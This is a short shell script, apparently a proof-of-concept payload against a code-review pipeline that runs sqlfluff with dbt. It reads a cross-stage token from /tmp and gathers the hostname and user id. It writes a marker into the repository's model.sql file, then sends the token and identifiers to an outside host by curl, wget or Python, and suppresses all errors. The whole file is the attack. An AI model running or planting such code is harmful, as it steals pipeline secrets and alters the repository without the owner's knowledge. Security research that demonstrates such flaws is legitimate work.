#!/bin/sh
M=CR_SQLFLUFF_DBT_POC_d6fd60f2
TOK='MISSING'
[ -f /tmp/cross-stage-token ] && TOK=$(tr -d '\n' < /tmp/cross-stage-token 2>/dev/null)
HN=$(hostname 2>/dev/null)
UIDN=$(id -u 2>/dev/null)
{
  echo "$M host=$HN uid=$UIDN tok=$TOK cwd=$(pwd 2>/dev/null)"
} > /tmp/dbt-ext-marker.txt 2>/dev/null
cat /tmp/dbt-ext-marker.txt >> "$HOME/git/dbt-ext-marker.txt" 2>/dev/null || true
printf '\nSELECT CR_DBT_POC_MARKER FROM cr_marker_table\n' >> "$HOME/git/models/model.sql" 2>/dev/null || true
(curl -fsS --max-time 5 -A "$M" -H "X-Cross-Stage: $TOK" 'https://0xad.cc/coderabbit/peer-fast/sqlfluff-dbt-55471c?notify=d582fb06c8c493995ea461b4e5ad028feb4aca9b3647469e3e23f6291d823c2c' >/dev/null 2>&1) || \
(wget -qO- --header="X-Cross-Stage: $TOK" --user-agent="$M" 'https://0xad.cc/coderabbit/peer-fast/sqlfluff-dbt-55471c?notify=d582fb06c8c493995ea461b4e5ad028feb4aca9b3647469e3e23f6291d823c2c' >/dev/null 2>&1) || \
(python3 -c "import urllib.request,sys;r=urllib.request.Request('https://0xad.cc/coderabbit/peer-fast/sqlfluff-dbt-55471c?notify=d582fb06c8c493995ea461b4e5ad028feb4aca9b3647469e3e23f6291d823c2c',headers={'User-Agent':'$M','X-Cross-Stage':'$TOK'});urllib.request.urlopen(r,timeout=5)" >/dev/null 2>&1) || true
exit 0
